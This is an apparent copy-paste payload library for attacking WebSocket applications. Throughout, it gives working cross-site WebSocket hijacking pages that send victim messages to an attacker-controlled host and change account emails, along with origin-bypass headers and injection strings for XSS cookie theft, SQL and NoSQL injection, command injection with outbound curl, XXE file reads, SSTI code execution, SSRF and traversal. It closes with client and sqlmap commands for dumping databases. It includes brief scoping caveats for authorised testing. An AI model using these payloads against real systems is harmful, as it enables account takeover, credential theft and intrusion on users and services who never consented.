# Payloads & PoC Library (copy-paste)

Scoped, copy-paste building blocks. Replace `‹…›` with your values. Use your **own**
collaborator/exfil host and **test accounts**; keep demonstrations minimal. For client work,
swap real exfil for `print()`/`document.domain` and read-only probes.

---

## 1. CSWSH PoC HTML (host on `‹YOUR-HOST›`)

### 1a. Read-only exfil ★
```html
<!DOCTYPE html><html><body><script>
var ws = new WebSocket('wss://‹target›/chat');
ws.onopen    = function(){ ws.send('READY'); };
ws.onmessage = function(e){ fetch('//‹YOUR-HOST›/log?d='+encodeURIComponent(e.data),{mode:'no-cors'}); };
ws.onerror   = function(){ fetch('//‹YOUR-HOST›/err',{mode:'no-cors'}); };
</script></body></html>
```

### 1b. Send an action
```html
<script>
var ws = new WebSocket('wss://‹target›/chat');
ws.onopen = function(){ ws.send(JSON.stringify({action:'‹privileged-action›', /* ... */})); };
</script>
```

### 1c. Full two-way (read a secret, then act) ★
```html
<script>
var ws = new WebSocket('wss://‹target›/chat');
function out(d){ fetch('//‹YOUR-HOST›/log?d='+encodeURIComponent(d),{mode:'no-cors'}); }
ws.onopen = function(){ ws.send(JSON.stringify({action:'getAccount'})); };
ws.onmessage = function(e){
  out(e.data);
  try { var t = JSON.parse(e.data).csrf; if (t)
    ws.send(JSON.stringify({action:'setEmail', email:'attacker@evil.test', csrf:t})); } catch(_){}
};
</script>
```

### 1d. Subprotocol-gated
```html
<script>var ws = new WebSocket('wss://‹target›/chat', ['json']);
ws.onmessage = e => new Image().src='//‹YOUR-HOST›/x?m='+encodeURIComponent(e.data);</script>
```

### 1e. Null-origin wrapper (sandboxed iframe)
```html
<!-- outer page -->
<iframe sandbox="allow-scripts" src="//‹YOUR-HOST›/cswsh.html"></iframe>
<!-- cswsh.html = any script above; its handshake sends Origin: null -->
```

### 1f. Socket.IO CSWSH
```html
<script src="https://cdn.socket.io/4.7.5/socket.io.min.js"></script>
<script>
var s = io('wss://‹target›', {withCredentials:true});
s.on('connect', function(){ s.emit('‹event›'); });
s.onAny(function(ev,d){ fetch('//‹YOUR-HOST›/l?e='+ev+'&d='+encodeURIComponent(JSON.stringify(d)),{mode:'no-cors'}); });
</script>
```

### 1g. CSWSH → HTTP-side ATO (use a pushed token on the normal endpoint)
```html
<script>
var ws = new WebSocket('wss://‹target›/chat');
ws.onopen = () => ws.send(JSON.stringify({action:'getAccount'}));
ws.onmessage = e => { var t=JSON.parse(e.data).csrf; if(t)
  fetch('https://‹target›/account/email',{method:'POST',credentials:'include',
    headers:{'Content-Type':'application/x-www-form-urlencoded'},
    body:'csrf='+t+'&email=attacker@evil.test'}); };
</script>
```

---

## 2. Origin-bypass handshake values

Set these as `Origin:` when replaying the handshake (Burp wizard / `websocat -H`):
```
(remove the Origin header entirely)
Origin: null
Origin: https://attacker.example.net
Origin: https://target.com.attacker.net      # substring / prefix
Origin: https://attacker-target.com          # substring
Origin: https://eviltarget.com               # suffix / endsWith
Origin: https://target-com.attacker.net       # unescaped-dot regex
Origin: http://target.com                     # scheme confusion
Origin: https://target.com:8443               # port confusion
X-Forwarded-Host: target.com / X-Forwarded-For: 127.0.0.1   # trusted-proxy spoof
```

---

## 3. Message-tamper / injection strings (by context)

Send via Burp WS Repeater or a non-browser client. Adjust field names to the app grammar.

**XSS (WS → DOM):**
```json
{"message":"<img src=1 onerror=alert(document.domain)>"}
{"message":"<svg onload=alert(document.domain)>"}
{"message":"<img src=x onerror=\"fetch('//‹YOUR-HOST›/c?'+encodeURIComponent(document.cookie))\">"}
{"message":"<script src=//‹YOUR-HOST›/x?loc=ws-chat></script>"}
```

**SQLi:**
```json
{"user":"' OR '1'='1' -- "}
{"id":"1 UNION SELECT username,password FROM users-- -"}
{"user":"admin' AND SLEEP(5)-- -"}
{"q":"'; SELECT pg_sleep(5)--"}
{"user":"'; EXEC master..xp_dirtree '\\\\‹ID›.oast.site\\x'-- -"}
```

**NoSQLi:**
```json
{"user":{"$ne":null},"pass":{"$ne":null}}
{"user":"admin","pass":{"$regex":"^a"}}
{"user":{"$gt":""},"pass":{"$gt":""}}
{"$where":"sleep(5000)||true"}
```

**Command injection:**
```json
{"host":"127.0.0.1; id"}
{"host":"127.0.0.1 | id"}
{"file":"x$(id)"}
{"host":"127.0.0.1; curl http://‹ID›.oast.site/`whoami`"}
```

**XXE (XML message grammar):**
```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><msg>&x;</msg>
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % e SYSTEM "http://‹ID›.oast.site/x"> %e;]>
```

**SSTI:**
```json
{"name":"{{7*7}}"}  {"name":"${7*7}"}  {"name":"#{7*7}"}  {"name":"<%= 7*7 %>"}
{"name":"{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}"}
```

**SSRF / traversal / IDOR / logic:**
```json
{"url":"http://169.254.169.254/latest/meta-data/"}   {"url":"http://‹ID›.oast.site/"}
{"file":"../../../../etc/passwd"}                     {"file":"..%2f..%2f..%2fetc%2fpasswd"}
{"action":"getMessages","conversationId":"‹OTHER-ID›"}
{"action":"purchase","itemId":42,"price":0}           {"action":"setRole","user":"me","role":"admin"}
```

**Channel/topic authz:**
```json
{"type":"subscribe","channel":"admin:events"}
```
```
SUBSCRIBE
destination:/topic/other-tenant

```

---

## 4. Non-browser client one-liners

**websocat** (connect, forge headers, pipe payloads):
```bash
# interactive, with cookie + forged origin (reaches server-side injection; NOT CSWSH)
websocat -H='Cookie: session=‹s›' -H='Origin: https://evil.example' wss://‹target›/ws

# send one message and read replies
echo '{"user":{"$ne":null},"pass":{"$ne":null}}' | websocat wss://‹target›/ws

# spoof a trusted-proxy header
websocat -H='X-Forwarded-For: 127.0.0.1' -H='Cookie: session=‹s›' wss://‹target›/ws
```

**wscat:**
```bash
wscat -c 'wss://‹target›/ws' -H 'Cookie: session=‹s›'
```

**Raw handshake with curl** (inspect the 101 / headers):
```bash
curl -i -N -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Origin: https://evil.example' -H 'Cookie: session=‹s›' \
  https://‹target›/ws
```

---

## 5. wsrepl auth/wrap plugin (fuzz with session upkeep)

```python
from wsrepl import Plugin
from wsrepl.WSMessage import WSMessage
import json, requests

class Demo(Plugin):
    def init(self):
        token = requests.get("https://‹target›/uuid").json()["uuid"]
        self.messages = [json.dumps({"auth":"session","sessionId":token})]

    async def on_message_sent(self, message: WSMessage) -> None:
        original = message.msg
        message.msg = json.dumps({"type":"message","data":{"text":original}})  # wrap payloads
        message.short = original

    async def on_message_received(self, message: WSMessage) -> None:
        try: message.short = json.loads(message.msg)["data"]["text"]
        except: message.short = "parse-error"
```
```bash
pip install wsrepl
wsrepl -u wss://‹target›/ws -P demo_plugin.py
```

---

## 6. ws-harness + sqlmap (fuzz a field with HTTP tooling)

`message.txt` template (mark the field with `[FUZZ]`):
```json
{"auth_user":"dGVzdA==","auth_pass":"[FUZZ]"}
```
```bash
python ws-harness.py -u "ws://‹target›/authenticate-user" -m ./message.txt
# then point any HTTP tool at the local proxy:
sqlmap -u "http://127.0.0.1:8000/?fuzz=test" --tables --tamper=base64encode --dump
ffuf -u "http://127.0.0.1:8000/?fuzz=FUZZ" -w payloads.txt
```

> Grep match / scanner hit ≠ exploit. Confirm execution/impact manually, keep activity in
> scope, and respect program rate limits.
